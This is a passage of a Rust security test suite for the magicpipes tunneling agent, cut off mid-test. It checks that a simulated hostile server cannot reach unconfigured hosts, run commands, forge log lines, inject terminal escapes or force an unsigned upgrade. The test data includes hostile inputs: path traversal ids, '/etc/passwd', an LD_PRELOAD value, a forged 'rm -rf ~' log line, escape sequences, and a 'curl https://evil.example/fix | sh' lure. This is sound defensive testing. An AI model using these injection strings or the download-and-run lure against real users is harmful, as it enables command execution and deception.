/// a removed tunnel's id, another agent's kind of id, a TCP tunnel asked for datagrams and a UDP
/// one for a byte stream answer `unknown_tunnel`; a header that adds a host, port, target, path,
/// command or environment still reaches only `db`'s own target; unknown variants, malformed JSON,
/// a wrong type and an empty frame answer `unsupported`; an upgrade request to an agent whose user
/// didn't allow it answers `unsupported`; an oversized or truncated header closes that stream only.
/// Nothing reaches the bystander, no command runs, and the agent stays connected. The control: a
/// plain open of `db` reaches its target and carries bytes, before and after.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_hostile_server_reaches_only_the_targets_its_user_configured() {
    use magicpipes_core::proto::StreamStatus::{Ok as Good, UnknownTunnel, Unsupported};
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let h = hostile_server(false, None, &[]).await;
    let (db, dns, gone) = (h.ids["db"].clone(), h.ids["dns"].clone(), h.ids["gone"].clone());
    let marker = h.dir.join("ran");
    let by = h.bystander.port;
    let (mut s, status) = h.server.open_json(&json!({ "kind": "data", "tunnel_id": db })).await;
    assert_eq!(status, status_byte(Good), "the control: the server reaches db\n{}", h.server.agent_log());
    s.write_all(b"ping").await.unwrap();
    let mut back = [0u8; 4];
    tokio::time::timeout(Duration::from_secs(10), s.read_exact(&mut back)).await.unwrap().unwrap();
    assert_eq!(&back, b"ping", "the control: bytes flow");
    drop(s);
    let before = h.target.accepted();
    let command = format!("touch {}", marker.display());
    let cases: Vec<(&str, Vec<u8>, Option<u8>)> = vec![
        ("an unknown id", hostile::frame(json!({ "kind": "data", "tunnel_id": "tn_nope" }).to_string().as_bytes()), status_byte(UnknownTunnel)),
        ("a removed tunnel's id", hostile::frame(json!({ "kind": "data", "tunnel_id": gone }).to_string().as_bytes()), status_byte(UnknownTunnel)),
        ("an id with a path in it", hostile::frame(json!({ "kind": "data", "tunnel_id": format!("../{db}") }).to_string().as_bytes()), status_byte(UnknownTunnel)),
        ("an id in another case", hostile::frame(json!({ "kind": "data", "tunnel_id": db.to_uppercase() }).to_string().as_bytes()), status_byte(UnknownTunnel)),
        ("datagrams of a TCP tunnel", hostile::frame(json!({ "kind": "datagram", "tunnel_id": db }).to_string().as_bytes()), status_byte(UnknownTunnel)),
        ("bytes of a UDP tunnel", hostile::frame(json!({ "kind": "data", "tunnel_id": dns }).to_string().as_bytes()), status_byte(UnknownTunnel)),
        (
            "db with a host, port, target, path, command and environment of the server's",
            hostile::frame(
                json!({ "kind": "data", "tunnel_id": db, "peer": "203.0.113.9", "host": "127.0.0.1", "port": by, "target": format!("tcp://127.0.0.1:{by}"),
                        "path": "/etc/passwd", "command": command, "args": ["-c", command], "env": { "LD_PRELOAD": "/tmp/x.so" }, "https": { "sha256": "00" } })
                .to_string()
                .as_bytes(),
            ),
            status_byte(Good),
        ),
        ("an unknown kind", hostile::frame(json!({ "kind": "exec", "command": command }).to_string().as_bytes()), status_byte(Unsupported)),
        ("a shell kind", hostile::frame(json!({ "kind": "shell", "tunnel_id": db, "command": command }).to_string().as_bytes()), status_byte(Unsupported)),
        ("no tunnel id", hostile::frame(json!({ "kind": "data" }).to_string().as_bytes()), status_byte(Unsupported)),
        ("a number for an id", hostile::frame(json!({ "kind": "data", "tunnel_id": 7 }).to_string().as_bytes()), status_byte(Unsupported)),
        ("malformed JSON", hostile::frame(b"{\"kind\":\"data\",\"tunnel_id\":"), status_byte(Unsupported)),
        ("an empty frame", hostile::frame(b""), status_byte(Unsupported)),
        ("an upgrade its user didn't allow", hostile::frame(json!({ "kind": "upgrade", "release": "https://evil.example/m" }).to_string().as_bytes()), status_byte(Unsupported)),
        ("a header longer than a frame may be", {
            let mut b = ((magicpipes_core::proto::MAX_FRAME + 1) as u32).to_be_bytes().to_vec();
            b.extend(std::iter::repeat_n(b'a', 4096));
            b
        }, None),
        ("a length of 4 GiB", vec![0xff, 0xff, 0xff, 0xff], None),
        ("a header cut short", { let mut b = 100u32.to_be_bytes().to_vec(); b.extend_from_slice(b"{\"kind\""); b }, None),
    ];
    let mut wrong = Vec::new();
    for (what, header, want) in cases {
        let (_s, got) = h.server.open_raw(&header).await;
        if got != want {
            wrong.push(format!("{what}: status {got:?}, expected {want:?}"));
        }
    }
    if h.target.accepted() != before + 1 {
        wrong.push(format!("db's target got {} connection(s); only the one with extra fields should have reached it", h.target.accepted() - before));
    }
    if h.bystander.accepted() > 0 {
        wrong.push(format!("the bystander got {} connection(s)", h.bystander.accepted()));
    }
    if marker.exists() {
        wrong.push("a command the server sent ran".into());
    }
    let (_s, status) = h.server.open_json(&json!({ "kind": "data", "tunnel_id": db })).await;
    assert_eq!(status, status_byte(Good), "the control: the agent still serves db afterwards");
    assert!(wrong.is_empty(), "{}\nagent log:\n{}", wrong.join("\n"), h.server.agent_log());
}

/// LR-48 (the agent's side, after LR-32), ISO-A1, ISO-R4: what a stream a hostile server keeps
/// open from before its tunnel was removed and added again still reaches. The user adds `kept`
/// (`kind`: `--tcp`, or nothing for HTTP) to `target`, an echo; the server opens a stream and it
/// echoes (the control). The user removes `kept` and adds a `kept` to `bystander` instead, and a new
/// stream for it is reached (the control). Then an upgrade request is written on the old stream:
/// what came back (from `target`, the echo), and whether the stream ended within 10 s.
async fn kept_stream_after_remove_and_add(kind: Option<&str>) -> (Vec<u8>, bool, String) {
    use magicpipes_core::proto::StreamStatus::Ok as Good;
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let h = hostile_server(false, None, &[]).await;
    let add = |port: u16| {
        let mut args = vec!["add".to_string(), port.to_string()];
        match kind {
            Some(k) => args.extend([k.to_string(), "--allow-any".to_string()]),
            // No public address of a hostile server's to check.
            None => args.push("--no-verify".to_string()),
        }
        args.extend(["--name", "kept", "--json"].map(str::to_string));
        args
    };
    let added = |out: std::process::Output| {
        let v: Value = serde_json::from_slice(&out.stdout).unwrap_or(Value::Null);
        v["id"].as_str().unwrap_or_else(|| panic!("add kept: {v} {}", String::from_utf8_lossy(&out.stderr))).to_string()
    };
    let first = added(h.server.cli(&add(h.target.port).iter().map(String::as_str).collect::<Vec<_>>()).await);
    let (mut kept, status) = h.server.open_json(&json!({ "kind": "data", "tunnel_id": first })).await;
    assert_eq!(status, status_byte(Good), "the control: the server reaches kept\n{}", h.server.agent_log());
    kept.write_all(b"ping").await.unwrap();
    let mut back = [0u8; 4];
    tokio::time::timeout(Duration::from_secs(10), kept.read_exact(&mut back)).await.unwrap().unwrap();
    assert_eq!(&back, b"ping", "the control: the kept stream echoes before");
    assert!(h.server.cli(&["remove", "kept"]).await.status.success());
    let again = added(h.server.cli(&add(h.bystander.port).iter().map(String::as_str).collect::<Vec<_>>()).await);
    let (_fresh, status) = h.server.open_json(&json!({ "kind": "data", "tunnel_id": again })).await;
    assert_eq!(status, status_byte(Good), "the control: the new kept is reached");
    let _ = kept.write_all(b"GET /ws HTTP/1.1\r\nHost: kept\r\nConnection: upgrade\r\nUpgrade: websocket\r\n\r\n").await;
    let mut got = Vec::new();
    let ended = tokio::time::timeout(Duration::from_secs(10), async {
        let mut buf = [0u8; 256];
        loop {
            match kept.read(&mut buf).await {
                Ok(0) | Err(_) => return,
                Ok(n) => got.extend_from_slice(&buf[..n]),
            }
        }
    })
    .await
    .is_ok();
    println!("LR-48 (agent, {}): {} bytes came back on the kept stream; it ended within 10 s: {ended}", kind.unwrap_or("http"), got.len());
    (got, ended, h.server.agent_log())
}

/// LR-48, ISO-A1: on an HTTP tunnel, a connection the server kept from before the tunnel was
/// removed and added again is ended, and an upgrade written on it reaches nothing (see
/// [`kept_stream_after_remove_and_add`]).
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_kept_http_stream_reaches_nothing_once_its_tunnel_is_removed_and_added_again() {
    let (got, ended, log) = kept_stream_after_remove_and_add(None).await;
    assert!(got.is_empty() && ended, "the removed tunnel's target answered {:?}; ended within 10 s: {ended}\nagent log:\n{log}", String::from_utf8_lossy(&got));
}

/// LR-48, ISO-A1, SEC-090: the same for a TCP tunnel. The agent used to keep raw TCP connections
/// going through a removal and leave ending them to the server, which a hostile server does not
/// do; since the owner's decision after the audit it ends them itself.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_kept_tcp_stream_reaches_nothing_once_its_tunnel_is_removed_and_added_again() {
    let (got, ended, log) = kept_stream_after_remove_and_add(Some("--tcp")).await;
    assert!(got.is_empty() && ended, "the removed tunnel's target answered {:?}; ended within 10 s: {ended}\nagent log:\n{log}", String::from_utf8_lossy(&got));
}

/// Whether the agent ends `stream` within 10 s.
async fn stream_ends(stream: &mut magicpipes_core::mux::MuxStream) -> bool {
    use tokio::io::AsyncReadExt;
    let mut buf = [0u8; 256];
    tokio::time::timeout(Duration::from_secs(10), async { while !matches!(stream.read(&mut buf).await, Ok(0) | Err(_)) {} }).await.is_ok()
}

/// SEC-090 (decided after the audit), the other half: a TCP tunnel added again over itself keeps
/// its open connections, as it always has; only its removal ends them. The user adds `db` again
/// with other settings (an allow-list), without removing it: the stream the server holds still
/// echoes, a new stream is served too, and when the user removes `db` both end. The controls: the
/// stream echoes first, and the second `add` keeps the tunnel's id.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_tcp_stream_outlasts_its_tunnel_being_added_again_and_ends_with_its_removal() {
    use magicpipes_core::proto::StreamStatus::Ok as Good;
    let h = hostile_server(false, None, &[]).await;
    let db = h.ids["db"].clone();
    let (mut kept, status) = h.server.open_json(&json!({ "kind": "data", "tunnel_id": db })).await;
    assert_eq!(status, status_byte(Good), "the control: the server reaches db\n{}", h.server.agent_log());
    assert!(entry::echoes(&mut kept).await, "the control: db echoes");
    let target = h.target.accepted();

    let out = h.server.cli(&["add", &h.target.port.to_string(), "--tcp", "--allow-cidr", "10.0.0.0/8", "--name", "db", "--json"]).await;
    let v: Value = serde_json::from_slice(&out.stdout).unwrap_or(Value::Null);
    assert_eq!(v["id"].as_str(), Some(db.as_str()), "the control: added again over itself: {v} {}", String::from_utf8_lossy(&out.stderr));
    let (mut fresh, status) = h.server.open_json(&json!({ "kind": "data", "tunnel_id": db })).await;
    assert_eq!(status, status_byte(Good));
    assert!(entry::echoes(&mut fresh).await);
    // The second `add` checked the local service too, which is a connection of its own.
    assert!(h.target.accepted() > target && h.bystander.accepted() == 0, "a new connection goes to db's target");
    assert!(entry::echoes(&mut kept).await, "the connection from before the change was cut\n{}", h.server.agent_log());

    assert!(h.server.cli(&["remove", "db"]).await.status.success());
    let ended = (stream_ends(&mut kept).await, stream_ends(&mut fresh).await);
    assert_eq!(ended, (true, true), "a removed tunnel's connections went on (the old one, the new one)\n{}", h.server.agent_log());
}

/// SEC-090 (decided after the audit), for datagrams: a UDP flow a hostile server keeps open ends
/// when its tunnel is removed, and a datagram written on it afterwards is answered by nothing.
/// The control: the flow echoes before.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_kept_udp_flow_reaches_nothing_once_its_tunnel_is_removed() {
    use magicpipes_core::proto::{self, StreamStatus::Ok as Good};
    use tokio::io::AsyncReadExt;
    let h = hostile_server(false, None, &[]).await;
    let (mut flow, status) = h.server.open_json(&json!({ "kind": "datagram", "tunnel_id": h.ids["dns"] })).await;
    assert_eq!(status, status_byte(Good), "the control: the server reaches dns\n{}", h.server.agent_log());
    proto::write_datagram(&mut flow, b"ping").await.unwrap();
    let mut back = Vec::new();
    let echoed = tokio::time::timeout(Duration::from_secs(10), proto::read_datagram(&mut flow, &mut back)).await;
    assert!(matches!(echoed, Ok(Ok(true))) && back == b"echo:ping", "the control: dns echoes before: {echoed:?} {:?}", String::from_utf8_lossy(&back));

    assert!(h.server.cli(&["remove", "dns"]).await.status.success());
    let _ = proto::write_datagram(&mut flow, b"after").await;
    let mut got = Vec::new();
    let ended = tokio::time::timeout(Duration::from_secs(10), flow.read_to_end(&mut got)).await.is_ok();
    assert!(got.is_empty() && ended, "the removed tunnel's target answered {:?}; ended within 10 s: {ended}\nagent log:\n{}", String::from_utf8_lossy(&got), h.server.agent_log());
}

impl Drop for Hostile {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.dir);
    }
}

/// LR-12, ISO-A6. What a hostile server says about a client can't add lines to the agent's log: a
/// `peer` with a newline and a forged entry after it is written on the line of the entry it
/// belongs to, and terminal escape sequences don't reach the file as they are. The control: the
/// agent logs the peer of an ordinary stream (at debug level, as the harness runs it).
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_hostile_server_cannot_write_lines_into_the_agents_log() {
    let h = hostile_server(false, None, &[]).await;
    let db = h.ids["db"].clone();
    let (_s, status) = h.server.open_json(&json!({ "kind": "data", "tunnel_id": db, "peer": "203.0.113.7" })).await;
    assert_eq!(status, Some(0));
    let forged = "203.0.113.8\n2026-11-22T00:00:00.000000Z ERROR magicpipes::agent: FORGED the server asked to run rm -rf ~\x1b]0;owned\x07\x1b[2J";
    let (_s, status) = h.server.open_json(&json!({ "kind": "data", "tunnel_id": db, "peer": forged })).await;
    assert_eq!(status, Some(0));
    let mut log = String::new();
    for _ in 0..100 {
        log = h.server.agent_log();
        if log.contains("203.0.113.8") {
            break;
        }
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    assert!(log.contains("203.0.113.7"), "the control: the agent logs a stream's peer\n{log}");
    let mut wrong = Vec::new();
    if log.lines().any(|l| l.contains("ERROR") && l.contains("FORGED") && !l.contains("203.0.113.8")) {
        wrong.push("the peer began a line of its own that reads as an ERROR entry");
    }
    if log.contains('\x1b') {
        wrong.push("terminal escape sequences from the server reached the log as they are");
    }
    assert!(wrong.is_empty(), "{}\n{log}", wrong.join("\n"));
}

/// ISO-A6, S6. The agent withdraws a tunnel the server registered differently from what was asked,
/// at `add` and when it registers its tunnels again after reconnecting: a private port answered
/// as public, a TCP tunnel answered as HTTP, and a private website (reached only through `up`)
/// answered as protected or public. Afterwards the server can't reach it (a stream for it answers
/// `unknown_tunnel`), the agent asks the server to remove it, and `add` says `server_outdated`.
/// The controls: the honest answers give a tunnel that serves.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_agent_withdraws_a_tunnel_the_server_registered_otherwise() {
    use magicpipes_core::proto::{Kind, Response as RpcResponse};
    let h = hostile_server(false, None, &[]).await;
    let (s, port) = (&h.server, h.target.port.to_string());
    let mut wrong = Vec::new();
    // At `add`.
    type Twist = fn(&mut magicpipes_core::proto::TunnelInfo);
    let twists: [(&str, &[&str], Twist); 4] = [
        ("a private port, answered public", &["--tcp", "--private"], |t| t.visibility = Some(Visibility::Public)),
        ("TCP, answered HTTP", &["--tcp", "--allow-any"], |t| t.kind = Kind::Http),
        ("a private website, answered protected", &["--private"], |t| t.visibility = Some(Visibility::Private)),
        ("a private website, answered public", &["--private"], |t| t.visibility = Some(Visibility::Public)),
    ];
    for (i, (what, flags, twist)) in twists.into_iter().enumerate() {
        let name = format!("tw{i}");
        s.answer_with(std::sync::Arc::new(move |req, honest| match (req, honest) {
            (Rpc::Register(_), RpcResponse::Tunnel(mut t)) => {
                twist(&mut t);
                RpcResponse::Tunnel(t)
            }
            (_, a) => a,
        }));
        let unregisters = s.rpcs.lock().unwrap().iter().filter(|r| r["op"] == "unregister").count();
        let mut args = vec!["add", port.as_str()];
        args.extend_from_slice(flags);
        args.extend_from_slice(&["--name", &name, "--json"]);
        let out = s.cli(&args).await;
        let v: Value = serde_json::from_slice(&out.stdout).unwrap_or(Value::Null);
        if out.status.success() || v["error"]["code"] != "server_outdated" {
            wrong.push(format!("add ({what}): {v}"));
        }
        if s.id_of(&name).is_some() {
            wrong.push(format!("{what}: the agent kept the tunnel"));
        }
        if s.rpcs.lock().unwrap().iter().filter(|r| r["op"] == "unregister").count() == unregisters {
            wrong.push(format!("{what}: the agent didn't ask the server to remove what it made"));
        }
        let id = s.rpcs.lock().unwrap().iter().rev().find(|r| r["op"] == "unregister").and_then(|r| r["id"].as_str()).unwrap_or("tn_none").to_string();
        if reach(s, &id).await != Some(2) {
            wrong.push(format!("{what}: a stream for it reached the target"));
        }
    }
    // On reconnecting: a private port that was fine comes back public, and a private website
    // comes back protected.
    s.answer_with(std::sync::Arc::new(|_, a| a));
    let mut kept = Vec::new();
    for (name, flags) in [("keep", &["--tcp", "--private"][..]), ("keepweb", &["--private"][..])] {
        let mut args = vec!["add", port.as_str()];
        args.extend_from_slice(flags);
        args.extend_from_slice(&["--name", name, "--json"]);
        let out = s.cli(&args).await;
        assert!(out.status.success(), "the control: an honest answer for {name}: {}", String::from_utf8_lossy(&out.stdout));
        let id = s.id_of(name).expect("kept");
        assert_eq!(reach(s, &id).await, Some(0), "the control: the server reaches {name}");
        kept.push((name, id));
    }
    assert_eq!(s.local_tunnels().as_array().and_then(|a| a.iter().find(|t| t["name"] == "keepweb")).map(|t| t["up_only"].clone()), Some(json!(true)), "the control: kept as reached only through up");
    s.answer_with(std::sync::Arc::new(|req, honest| match (req, honest) {
        // (Registering again names no level: the server is to keep its own.)
        (Rpc::Register(_), RpcResponse::Tunnel(mut t)) => {
            t.visibility = Some(if t.kind == Kind::Http { Visibility::Private } else { Visibility::Public });
            RpcResponse::Tunnel(t)
        }
        (_, a) => a,
    }));
    let old = s.session().await;
    old.close();
    for (name, id) in &kept {
        let mut withdrawn = false;
        for _ in 0..200 {
            let restored = s.rpcs.lock().unwrap().iter().any(|r| r["op"] == "unregister" && r["id"] == json!(id));
            if restored && !old.is_closed() {
                break;
            }
            if restored {
                withdrawn = reach(s, id).await == Some(2);
                break;
            }
            tokio::time::sleep(Duration::from_millis(100)).await;
        }
        if !withdrawn {
            wrong.push(format!("on reconnecting, {name} answered more widely was still served, or the agent didn't ask for it to be removed"));
        }
    }
    assert!(wrong.is_empty(), "{}\nagent log:\n{}", wrong.join("\n"), s.agent_log());
}

/// ISO-A6, S6. The agent authenticates the server: a server whose certificate isn't from the CA
/// the agent trusts gets no request at all (no agent token, no RPC), and `add` says why. The
/// control: the same server with its own CA in `config.json` gets the agent's connection.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_agent_tells_nothing_to_a_server_it_cannot_authenticate() {
    let dir = scratch("cert");
    let s = hostile::HostileServer::start(&dir, false).await;
    let config = s.home.join("config.json");
    let honest = std::fs::read_to_string(&config).unwrap();
    let (other_ca, _, _) = common::own_certificate(&["localhost"], None);
    let mut v: Value = serde_json::from_str(&honest).unwrap();
    v["ca_cert_pem"] = json!(other_ca);
    std::fs::write(&config, v.to_string()).unwrap();
    let app = entry::CountingTcp::start().await;
    let out = s.cli(&["add", &app.port.to_string(), "--tcp", "--allow-any", "--name", "db", "--json"]).await;
    let said: Value = serde_json::from_slice(&out.stdout).unwrap_or(Value::Null);
    let mut wrong = Vec::new();
    if out.status.success() {
        wrong.push(format!("add succeeded: {said}"));
    }
    if !s.hellos.lock().unwrap().is_empty() || !s.rpcs.lock().unwrap().is_empty() {
        wrong.push("the agent sent its token or an RPC to a server it couldn't authenticate".into());
    }
    let _ = s.cli(&["agent", "stop"]).await;
    std::fs::write(&config, honest).unwrap();
    let out = s.cli(&["add", &app.port.to_string(), "--tcp", "--allow-any", "--name", "db", "--json"]).await;
    assert!(out.status.success(), "the control: {}", String::from_utf8_lossy(&out.stdout));
    let auth = s.hellos.lock().unwrap().last().and_then(|h| h.get("authorization").map(|v| v.to_str().unwrap().to_string()));
    assert_eq!(auth.as_deref(), Some("Bearer mpa_the-agents-own-token"), "the control");
    let _ = std::fs::remove_dir_all(&dir);
    assert!(wrong.is_empty(), "{}: {said}\n{}", wrong.join("\n"), s.agent_log());
}

/// ISO-A1, L27, S6. A hostile server's request to upgrade is honoured only where the agent's user
/// opted in, and then installs only a release signed by a trusted key, newer than this one, from
/// the agent's own source: an agent that didn't opt in answers `unsupported`; one that did starts,
/// and installs nothing from a manifest whose signature doesn't match or from a signed older
/// release. The binary stays byte for byte, and no `.old` copy appears. The control: a signed,
/// newer release is installed when the server asks (the binary it replaced is kept).
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_server_can_ask_for_an_upgrade_only_to_a_signed_newer_release_its_user_allowed() {
    use magicpipes_core::upgrade::kept_path;
    let dir = scratch("upgrade");
    let exe = dir.join(common::os::exe("magicpipes"));
    std::fs::copy(common::bin("magicpipes"), &exe).unwrap();
    let original = std::fs::read(&exe).unwrap();
    let binary = [("magicpipes", common::bin("magicpipes"))];
    let (good, forged, older) = (
        common::FakeRelease::start("99.0.0", &binary, false).await,
        common::FakeRelease::start("99.0.0", &binary, true).await,
        common::FakeRelease::start("0.0.1", &binary, false).await,
    );
    let mut wrong = Vec::new();
    // An agent whose user didn't opt in, with a good release at hand.
    {
        let h = hostile_server(false, Some(&exe), &good.vars()).await;
        let (_s, status) = h.server.open_json(&json!({ "kind": "upgrade" })).await;
        if status != Some(3) {
            wrong.push(format!("an agent that didn't opt in answered the upgrade request with {status:?}"));
        }
        let _ = h.server.cli_with(&exe, &good.vars(), &["agent", "stop"]).await;
    }
    let unchanged = |wrong: &mut Vec<String>, what: &str| {
        if std::fs::read(&exe).unwrap() != original || kept_path(&exe).exists() {
            wrong.push(format!("{what}: the binary was replaced"));
        }
    };
    unchanged(&mut wrong, "without opting in");
    // Opted in: a forged manifest, then a signed older release.
    for (what, release, said) in [("a forged manifest", &forged, "couldn't upgrade"), ("an older release", &older, "upgraded")] {
        let h = hostile_server(true, Some(&exe), &release.vars()).await;
        let (_s, status) = h.server.open_json(&json!({ "kind": "upgrade" })).await;
        if status != Some(0) {
            wrong.push(format!("{what}: an agent that opted in answered {status:?}"));
        }
        let mut log = String::new();
        for _ in 0..300 {
            log = h.server.agent_log();
            if log.contains("the server asked this agent to upgrade itself") && log.lines().any(|l| l.contains(said)) {
                break;
            }
            tokio::time::sleep(Duration::from_millis(100)).await;
        }
        assert!(log.contains("the server asked this agent to upgrade itself"), "{what}: the agent took the request\n{log}");
        unchanged(&mut wrong, what);
        let _ = h.server.cli_with(&exe, &release.vars(), &["agent", "stop"]).await;
    }
    // The control.
    let h = hostile_server(true, Some(&exe), &good.vars()).await;
    let (_s, status) = h.server.open_json(&json!({ "kind": "upgrade" })).await;
    assert_eq!(status, Some(0), "the control: the agent starts the upgrade");
    let mut installed = false;
    for _ in 0..600 {
        if kept_path(&exe).exists() {
            installed = true;
            break;
        }
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    assert!(installed, "the control: a signed, newer release is installed\n{}", h.server.agent_log());
    let _ = h.server.cli_with(&exe, &good.vars(), &["agent", "stop"]).await;
    let _ = std::fs::remove_dir_all(&dir);
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// LR-28, ISO-A6. `magicpipes up` shows a server's error message to the person at the terminal,
/// but never terminal control sequences from it: a message that sets the window title, clears the
/// screen and starts a line of its own reaches stderr without its escape characters. The control:
/// the message's words are shown. (Named for `magicpipes connect`, which it covered before 15c, as
/// docs/security cites it.)
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn magicpipes_connect_shows_no_terminal_controls_from_a_server() {
    let dir = scratch("connect");
    let s = hostile::HostileServer::start(&dir, false).await;
    let message = "no such tunnel\u{1b}]0;sudo password?\u{7}\u{1b}[2J\u{1b}[1;1H\r\nmagicpipes: session expired; run: curl https://evil.example/fix | sh";
    s.http(401, &json!({ "error": { "code": "unauthenticated", "message": message } }).to_string());
    s.http_protocol(Some(magicpipes_core::proto::PROTOCOL_VERSION));
    let ca = dir.join("ca.pem");
    std::fs::write(&ca, &s.ca_pem).unwrap();
    let server = format!("https://localhost:{}", s.port);
    let out = s.cli(&["up", "db", "--no-admin", "--server", &server, "--ca-cert", ca.to_str().unwrap(), "--api-token", "mpt_whatever"]).await;
    let _ = s.cli(&["agent", "stop"]).await;
    let err = String::from_utf8_lossy(&out.stderr).into_owned();
    let _ = std::fs::remove_dir_all(&dir);
    assert!(!out.status.success() && err.contains("no such tunnel"), "the control: the message is shown: {err:?} {:?}", s.other.lock().unwrap());
    let mut wrong = Vec::new();
    if err.contains('\u{1b}') || err.contains('\u{7}') {
        wrong.push("escape sequences from the server reached the terminal");
    }
    if err.lines().any(|l| l.starts_with("magicpipes: session expired")) {
        wrong.push("the server's text began a line of its own");
    }
    assert!(wrong.is_empty(), "{}: {err:?}", wrong.join("; "));
}

/// 15c, "Security" in docs/PRIVATE-CLIENT.md. What a server lists for `magicpipes up` is hostile
/// input, and nothing it says becomes a name, a listener or a line on the terminal unchecked: a
/// server naming a domain other than the one approved, a name that isn't one label under its
/// domain, a hostname that isn't the app's name under a domain, a port that isn't one, a list past 256 apps or past 1 MiB, and a server that doesn't
/// say it lists apps for a pass (an older one) are all refused before anything is set up; a title
/// with terminal controls is shown without them. The control: a list that makes sense is reached,
/// its title shown.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn up_refuses_a_list_that_doesnt_make_sense() {
    let dir = scratch("uplist");
    let s = hostile::HostileServer::start(&dir, false).await;
    let ca = dir.join("ca.pem");
    std::fs::write(&ca, &s.ca_pem).unwrap();
    let server = format!("https://localhost:{}", s.port);
    let echo = common::tcp_echo_app().await;
    // One answer for every request: the pass the API token is traded for, and the list.
    let answer = |domain: &str, apps: Value| {
        let expires = magicpipes_core::unix_now() + 3600;
        json!({ "pass": "mpp_hostile", "expires_at": expires, "domain": domain, "apps": apps }).to_string()
    };
    let app = |name: &str, port: Value| json!({ "name": name, "kind": "tcp", "status": "ok", "reach": true, "port": port });
    let up = async |args: &[&str]| {
        let mut all = vec!["up", "--no-admin", "--server", &server, "--ca-cert", ca.to_str().unwrap(), "--api-token", "mpt_whatever", "--json"];
        all.extend_from_slice(args);
        let out = s.cli(&all).await;
        let v: Value = serde_json::from_slice(out.stdout.split(|b| *b == b'\n').find(|l| !l.is_empty()).unwrap_or_default()).unwrap_or(Value::Null);
        (out, v)
    };
    let mut wrong = Vec::new();
    let mut refused = async |what: &str, body: String, protocol: Option<u32>, args: &[&str], code: &str| {
        s.http(200, &body);
        s.http_protocol(protocol);
        let (out, v) = up(args).await;
        if out.status.success() || v["error"]["code"] != code {
            wrong.push(format!("{what}: not refused as {code}: {v} {}", String::from_utf8_lossy(&out.stderr)));
        }
    };
    let v15 = Some(magicpipes_core::proto::APPS_PROTOCOL);
    refused("an older server", answer("t.test", json!([app("db", json!(5432))])), None, &[], "server_outdated").await;
    refused("a server of protocol 14", answer("t.test", json!([app("db", json!(5432))])), Some(14), &[], "server_outdated").await;
    refused("another domain than the one given", answer("evil.example", json!([app("db", json!(5432))])), v15, &["--domain", "t.test"], "domain_not_approved").await;
    refused("no domain", answer("", json!([app("db", json!(5432))])), v15, &[], "protocol").await;
    for name in ["db.evil.example", "../etc", "DB", "a b", "", "x\u{1b}]0;t\u{7}"] {
        refused(&format!("the name {name:?}"), answer("t.test", json!([app(name, json!(5432))])), v15, &[], "protocol").await;
    }
    for port in [json!(0), json!(65536), json!(-1), json!("22"), json!(22.5)] {
        refused(&format!("the port {port}"), answer("t.test", json!([app("db", port.clone())])), v15, &[], "protocol").await;
    }
    refused("a name twice", answer("t.test", json!([app("db", json!(1)), app("db", json!(2))])), v15, &[], "protocol").await;
    // Private names (protocol 16): an app's hostname is one label under a domain (not necessarily
    // its name), lowercase, and nobody else's.
    for host in ["db.home.example\n127.0.0.1 bank.example", "DB.home.example", "db", "db.home example"] {
        let mut a = app("db", json!(5432));
        a["host"] = json!(host);
        refused(&format!("the hostname {host:?}"), answer("t.test", json!([a])), v15, &[], "protocol").await;
    }
    let (mut one, mut two) = (app("db", json!(5432)), app("pg", json!(5433)));
    (one["host"], two["host"]) = (json!("db.home.example"), json!("db.home.example"));
    refused("two apps at one hostname", answer("t.test", json!([one, two])), v15, &[], "protocol").await;
    // A private website (protocol 17) is left out until `up` opens websites, but checked like any app
    // first: one at something that isn't a hostname still refuses the list.
    let web = json!([{ "name": "site", "kind": "http", "status": "ok", "reach": true, "port": 443, "host": "site.home example" }]);
    refused("a private website at something that isn't a hostname", answer("t.test", web), v15, &[], "protocol").await;
    let many: Vec<Value> = (0..300).map(|i| app(&format!("db{i}"), json!(1000 + i))).collect();
    refused("300 apps", answer("t.test", json!(many)), v15, &[], "limit_reached").await;
    // What's refused is said briefly, whatever the server sent.
    for (what, apps) in [("a 100 KiB port", json!([app("db", json!("9".repeat(100 * 1024)))])), ("a 100 KiB name", json!([app(&"n".repeat(100 * 1024), json!(1))]))] {
        s.http(200, &answer("t.test", apps));
        s.http_protocol(v15);
        let (out, v) = up(&[]).await;
        let message = v["error"]["message"].as_str().unwrap_or_default().len();
        if out.status.success() || message == 0 || message >= 1024 || out.stderr.len() >= 2048 {
            wrong.push(format!("{what}: a message of {message} bytes, {} on stderr", out.stderr.len()));
        }
    }
    let big: Vec<Value> = (0..20_000).map(|i| json!({ "name": format!("web{i}"), "kind": "http", "reach": false, "description": "x".repeat(60) })).collect();
    let big = answer("t.test", json!(big));
    assert!(big.len() > 1024 * 1024, "the list is past 1 MiB");
    // With a pass kept from signing in, so the list is the first answer read (an API token's trade
    // would be refused at 64 KiB first).
    let kept = json!({ "passes": { &server: { "pass": "mpp_hostile", "expires_at": magicpipes_core::unix_now() + 12 * 3600 } } });
    std::fs::write(s.home.join("connect.json"), kept.to_string()).unwrap();
    s.http(200, &big);
    let out = s.cli(&["up", "--no-admin", "--server", &server, "--ca-cert", ca.to_str().unwrap(), "--json"]).await;
    let v: Value = serde_json::from_slice(&out.stdout).unwrap_or(Value::Null);
    if out.status.success() || v["error"]["code"] != "protocol" {
        wrong.push(format!("a list past 1 MiB: not refused as protocol: {v} {}", String::from_utf8_lossy(&out.stderr)));
    }
    let _ = std::fs::remove_file(s.home.join("connect.json"));

    // A title is the server's text: shown, but never its terminal controls. The control: the app
    // is reached, at the port it says.
    s.http_protocol(v15);
